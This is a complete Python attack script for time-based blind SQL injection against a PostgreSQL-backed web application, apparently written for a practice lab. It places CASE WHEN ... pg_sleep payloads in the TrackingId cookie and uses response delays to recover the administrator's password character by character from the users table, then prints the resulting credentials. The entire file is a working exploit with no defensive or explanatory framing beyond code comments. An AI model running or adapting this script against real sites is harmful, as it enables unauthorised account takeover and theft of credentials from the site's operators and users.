import requests
import time


# TARGET CONFIGURATION

URL      = ""
SESSION  = ""
TRACKING = ""

PASSWORD_LENGTH = 20
CHARSET = "abcdefghijklmnopqrstuvwxyz0123456789"
TARGET_USER = "administrator"
SLEEP_TIME = 5  # seconds to sleep when condition is true
THRESHOLD  = 3  # seconds to consider as "true" response



def build_payload(tracking: str, position: int, char: str) -> str:
    """
    Constructs the SQLi payload for PostgreSQL Time-based injection.
    Uses CASE WHEN to conditionally trigger pg_sleep().
    Uses CHR() to avoid single quote issues inside the payload.
    """
    # Convert char to CHR() representation
    char_chr = f"CHR({ord(char)})"

    return (
        f"{tracking}'||(SELECT CASE WHEN SUBSTR(password,{position},1)={char_chr} "
        f"THEN pg_sleep({SLEEP_TIME}) ELSE pg_sleep(0) END FROM users WHERE username={build_chr(TARGET_USER)})--"
    )


def build_chr(text: str) -> str:
    """Converts a string to PostgreSQL CHR() concatenation to avoid quotes."""
    return "||".join([f"CHR({ord(c)})" for c in text])


def oracle(response: requests.Response, elapsed: float) -> bool:
    """
    Evaluates response time to determine if condition was true.
    If response took longer than THRESHOLD seconds, condition is true.
    """
    return elapsed >= THRESHOLD


def extract_password() -> str:
    """
    Iterates over each character position of the target password,
    brute-forcing each position against the defined charset.
    """
    password = ""

    for position in range(1, PASSWORD_LENGTH + 1):
        char_found = False

        for char in CHARSET:
            cookies = {
                "TrackingId": build_payload(TRACKING, position, char),
                "session": SESSION
            }

            start = time.time()
            response = requests.get(URL, cookies=cookies)
            elapsed = time.time() - start

            if oracle(response, elapsed):
                password += char
                print(f"[+] Position {position:02d}: '{char}' found → Current password: {password} ({elapsed:.2f}s)")
                char_found = True
                break

        if not char_found:
            print(f"[-] Position {position:02d}: No matching character found.")

    return password



# ENTRY POINT

if __name__ == "__main__":
    print(f"[*] Starting time-based blind SQLi extraction against '{TARGET_USER}'")
    print(f"[*] Target: {URL}")
    print(f"[*] Sleep time: {SLEEP_TIME}s | Threshold: {THRESHOLD}s")
    print(f"[*] Password length: {PASSWORD_LENGTH}\n")

    password = extract_password()

    print(f"\n[*] Extraction complete.")
    print(f"[*] Credentials → {TARGET_USER}:{password}")

#test